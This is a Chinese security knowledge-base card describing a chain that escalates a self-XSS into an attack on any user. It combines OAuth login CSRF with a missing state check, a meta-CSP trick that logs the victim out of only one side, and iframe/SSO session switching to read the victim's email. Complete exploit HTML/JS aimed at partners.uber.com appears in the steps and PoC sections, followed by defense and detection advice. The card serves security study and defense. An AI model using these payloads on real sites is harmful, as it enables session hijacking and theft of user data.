---
id: web-generic-xss-self-xss-oauth-login-csrf-iframe-sso-escalation
title: Self-XSS 经 OAuth 登录 CSRF 放大为可打任意用户：无 state 的回调 /oauth/callback?code= 把受害者登进攻击者账号，借 iframe + SSO 切回受害者会话并同源读取其资料
type: scenario
domain: web
path: web/generic/xss
technique: self-xss-oauth-login-csrf-iframe-sso-escalation
tags:
- xss
- self-xss
- stored-xss
- oauth
- login-csrf
- sso
- iframe
- csp
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1323
  verified_at: '2026-12-16T15:00:13+08:00'
  notes: 已对照原文与 5 张图核对：图01/02 profile 地址字段 <script>alert(document.domain);</script> 弹 partners.uber.com（self-XSS）；图03 显示 oauth/authorize 无 state、callback code 回调；图05 最终弹同源 iframe 读出的 uber-driver-us2@fin1te.net；卡内 OAuth 无 state 登录 CSRF → CSP img-src 只登出一边 → profile 执行 payload → iframe+SSO 切回受害者并读 email 的链条与原文一致，setTimeout 9000 对应原文。与 web-generic-xss-self-xss-csrf-auto-create（enctype=text/plain 表单 CSRF 自动创建）及 oauth-missing-state-account-link（账号绑定）机制不同，dedup 仅自匹配，非重复。
url: /docs/web/generic/xss/web-generic-xss-self-xss-oauth-login-csrf-iframe-sso-escalation/
draft: false
kb_aliases:
- self-XSS 变 good-XSS
- self-XSS OAuth 登录 CSRF
- OAuth 回调 CSRF 放大 self-XSS
- self-XSS 放大链
- iframe SSO 会话切回读取
- login CSRF 触发存储型 XSS
---

## 一句话结论

存储型 XSS 只在自己账号的 profile 字段渲染（self-XSS）时，可借 OAuth 流程的缺陷放大成打任意用户：OAuth 回调 `/oauth/callback?code=` 不校验 `state`（登录 CSRF），且登出/登录经由同一 IdP（login 域）SSO。攻击者先把自己的 XSS payload 存进 profile，再诱导已登录的受害者访问攻击页面：用 CSP `img-src` 只放行目标站域名、把 `partners.…/logout/` 到 `login.…/logout` 的 302 拦掉（只登出目标站、保留 IdP 会话），用 `img` 的 `onerror`（CSP 违规即触发）逐步推进 → 拿攻击者自己的 `code` 调 `/oauth/callback` 把受害者登录进攻击者账号 → 打开 `/profile/` 执行攻击者预置的 payload → payload 在 iframe 里用同样 CSP 技巧经 SSO 把受害者登回自己的账号，再嵌一个同源 `/profile/` iframe 读其 DOM（正则取 email）完成实打实的数据读取。

## 原理

- **self-XSS 的边界**：存储的 `<script>alert(document.domain);</script>` 只在攻击者自己的 profile 页面渲染，别的用户看不到 → 常规认知“只能弹自己”。
- **登录 CSRF（OAuth 缺 state）**：`/oauth/callback?code=...` 不校验 `state`、不检查该 code 是否属于当前浏览器会话；攻击者可先用自己的账号走登录流程，拿到一个未消费的 `code`（在回调 URL 中），再让受害者浏览器访问 `/oauth/callback?code=<攻击者的 code>` → 受害者的 partners 会话被换成攻击者账号（login CSRF）。
- **登出 CSRF + CSP 只登出一边**：`partners…/logout/` 会 302 到 `login…/logout/`（把 IdP SSO 会话也登出）。在攻击页面加 `<meta http-equiv="Content-Security-Policy" content="img-src https://partners.…">`，任何向 `login…` 的图片请求被 CSP 拦截，于是 302 链断在 `login…` 前：只登出 `partners`，`login…` 的 SSO 会话保留。被 CSP 拦掉的 `img` 会触发 `onerror`，恰好当作“上一步已完成”的流程信号。
- **逐步推进到 self-XSS 触发**：
  1. `<img src="https://partners…/logout/" onerror="login();">` → 只登出 partners（onerror 由 CSP 阻断 302 触发）；
  2. `login()`：新建 img 请求 `https://partners…/login/` 启动登录（否则应用不接受回调）；其 302 到 `login…/oauth/authorize` 被 CSP 拦 → `onerror=redir`；
  3. `redir()`：从 `location.hash` 取攻击者的 code，用 img 请求 `https://partners…/oauth/callback?code=<code>`（同源被允许）→ 受害者登录进攻击者账号 → 该 img 得到 HTML 响应必然 error → `onerror` 里 `window.location='https://partners…/profile/'` → 渲染攻击者预置 payload。
- **payload 内切回受害者会话并外带**：payload 在 `partners…` 源内执行：
  - 建 iframe 加载攻击者页（同样 CSP 技巧：`img-src partners…` 下 `<img src="https://partners…/logout/" onerror="redir();">` → `window.location='https://partners…/login/'`）；因为受害者 `login…` 的 SSO 会话仍在，自动把它登回**受害者自己**的账号；
  - `setTimeout(9000)` 后新建 iframe `src=https://partners…/profile/`：这是受害者自己的 profile；由于 profile 页未设 `X-Frame-Options`，且 iframe 与顶层同源（同为 partners…），可读 `contentWindow.document.body.innerHTML`，正则 `/value="([^"]+)" name="email"/` 取出受害者 email（alert 出来）。
- 关键点：payload 的 JS 在顶层一直存活（攻击者账号页面已加载的脚本不会随 iframe 里换会话而消失），iframe 里的会话切换后顶层仍能以同源读取其内容。

## 触发条件

- 存在只在本人可见的存储型 XSS 字段（profile 地址等，self-XSS）。
- OAuth 授权码回调不校验 `state`（可被直接带任意攻击者 `code` 调用）且服务端不校验 code 与会话的绑定 → 登录 CSRF。
- 目标站与 IdP 共用同一（父域/子公司）SSO 账号，受害者对 `login…` 的会话有效；`/logout` 会级联登出到 IdP；登录/登出接口无 CSRF 防护。
- 攻击页面可通过 `<meta http-equiv="Content-Security-Policy">` 控制自身 img-src（普通页面都行）；浏览器执行 meta CSP。
- profile 页未设置 `X-Frame-Options`（或为同源可嵌），允许同源 iframe 读取。
- 随后所有跨站 img 请求能携带目标站/IdP 的会话 Cookie（当时浏览器的 `SameSite` 默认行为允许；现代默认 Lax 会限制跨站子资源 Cookie）。

## 利用步骤

1. 在攻击者账号的 profile 字段保存 `<script>alert(document.domain);</script>`，确认只有在自己的 profile 页会弹（self-XSS）。
2. 攻击者账号发起 OAuth 登录，在 `login…` 授权后停在 `/oauth/callback?code=<C>`，记下这个未使用的 `code`（不完成换 cookie）。
3. 构造攻击页面（HTML）：
   ```html
   <meta http-equiv="Content-Security-Policy" content="img-src https://partners.uber.com">
   <img src="https://partners.uber.com/logout/" onerror="login();">
   <script>
   var login = function() {
       var img = document.createElement('img');
       img.src = 'https://partners.uber.com/login/';
       img.onerror = redir;
   }
   var redir = function() {
       var code = window.location.hash.slice(1);   // 攻击者把 #C 放进链接
       var img2 = document.createElement('img');
       img2.src = 'https://partners.uber.com/oauth/callback?code=' + code;
       img2.onerror = function() { window.location = 'https://partners.uber.com/profile/'; }
   }
   </script>
   ```
4. 把 `#<code>` 放进攻击页面链接发给已登录的受害者；受害者浏览器被登出 partners（保留 login… 会话）→ 被登入攻击者账号 → 跳到攻击者 profile → 预置 `<script>` 执行（payload）。
5. 预置 payload（步骤 3）：
   ```html
   <script>
   var loginIframe = document.createElement('iframe');
   loginIframe.setAttribute('src', 'https://<attacker>/login-target.html');
   document.body.appendChild(loginIframe);
   setTimeout(function() {
       var profileIframe = document.createElement('iframe');
       profileIframe.setAttribute('src', 'https://partners.uber.com/profile/');
       profileIframe.setAttribute('id', 'pi');
       document.body.appendChild(profileIframe);
       profileIframe.onload = function() {
           var d = document.getElementById('pi').contentWindow.document.body.innerHTML;
           var m = /value="([^"]+)" name="email"/.exec(d);
           alert(m[1]);
       }
   }, 9000);
   </script>
   ```
   `login-target.html`（攻击者页）再用 CSP 技巧：`<meta http-equiv="Content-Security-Policy" content="img-src partners.uber.com"><img src="https://partners.uber.com/logout/" onerror="redir();"><script>var redir=function(){window.location='https://partners.uber.com/login/';}</script>` → SSO 把受害者登回自己的账号。
6. 同源 iframe 加载受害者 profile 后读 DOM 拿到 email（原文用 alert 验证）。

## PoC

```html
<!-- 攻击页 1：只登出 partners（CSP 拦掉 login.uber.com 的登出 302），再用攻击者 code 登录 -->
<meta http-equiv="Content-Security-Policy" content="img-src https://partners.uber.com">
<img src="https://partners.uber.com/logout/" onerror="login();">
<script>
  function login() {
    var i = document.createElement('img');
    i.src = 'https://partners.uber.com/login/';
    i.onerror = redir;
  }
  function redir() {
    var code = window.location.hash.slice(1);
    var i2 = document.createElement('img');
    i2.src = 'https://partners.uber.com/oauth/callback?code=' + code;
    i2.onerror = function () { window.location = 'https://partners.uber.com/profile/'; };
  }
</script>
```

```html
<!-- 存进攻击者 profile 的 self-XSS payload：iframe 内登出攻击者并 SSO 登回受害者，再同源读 profile -->
<script>
  var f = document.createElement('iframe');
  f.src = 'https://<attacker>/login-target.html';
  document.body.appendChild(f);
  setTimeout(function () {
    var p = document.createElement('iframe');
    p.src = 'https://partners.uber.com/profile/'; p.id = 'pi';
    document.body.appendChild(p);
    p.onload = function () {
      var html = document.getElementById('pi').contentWindow.document.body.innerHTML;
      alert(/value="([^"]+)" name="email"/.exec(html)[1]);
    };
  }, 9000);
</script>
```

## 变体与关联

- 变体：夹在中间的 `login-target.html` 若换到同源页面可直接减少 CSP 面；跨域 iframe 只用 CSP 技巧完成 logout→SSO login。
- 变体：同 `state` 缺失也可做账号绑定 CSRF（让受害者账号绑攻击者 OAuth 身份）；登录 CSRF 成功后还可做“被登出他人账号/会话固定”等。
- 变体：若 profile 页设了 X-Frame-Options，可改用 `window.open` 新窗口同源读取或 postMessage 类利用。
- 关联：[[web-generic-xss-self-xss-csrf-auto-create]]（另一种 self-XSS 放大：CSRF 自动创建资源）、[[web-generic-oauth-missing-state-account-link-csrf-takeover]]、[[web-generic-oauth-referer-callback-host-token-leak-login-csrf-ato]]、[[web-generic-xss-csp-img-src-block-idp-redirect-onerror-step-flow]]（本链所用的 CSP img-src 定向拦截/onerror 流程控制原语）。
- 边界：OAuth 校验 `state`、回调拒绝与发起会话无关的 code 时登录 CSRF 失效；IdP 无既有 SSO 会话/不随登出级联时切不回；X-Frame-Options 阻断同源 iframe 读取时不可行；现代浏览器 `SameSite=Lax/Strict` 会阻断跨站 img 带 Cookie。

## 检测与防御

- 修复根因（self-XSS）：所有资料字段输出/入库前 HTML 编码/净化，不能靠“只有本人可见”。
- OAuth：每次授权生成并校验 `state`（绑定会话、一次性）；回调拒绝未绑定会话的 code；短时内重复使用/异常 code。
- 登出/登录接口：CSRF token、校验 Origin/Referer，POST 化；IdP 登出级联需有防护或提示。
- 会话：`SameSite=Lax/Strict` 会话 Cookie；关键页面设 `X-Frame-Options: DENY/SAMEORIGIN` 或 CSP `frame-ancestors 'none'`。
- 检测：短时间账户快速切换（A 登出→B 登录→B 登出→A 登录）的登录日志；`/oauth/callback` 同一 code 多次出现/来源异常；监控异常 iframe 访问 `/profile/`。
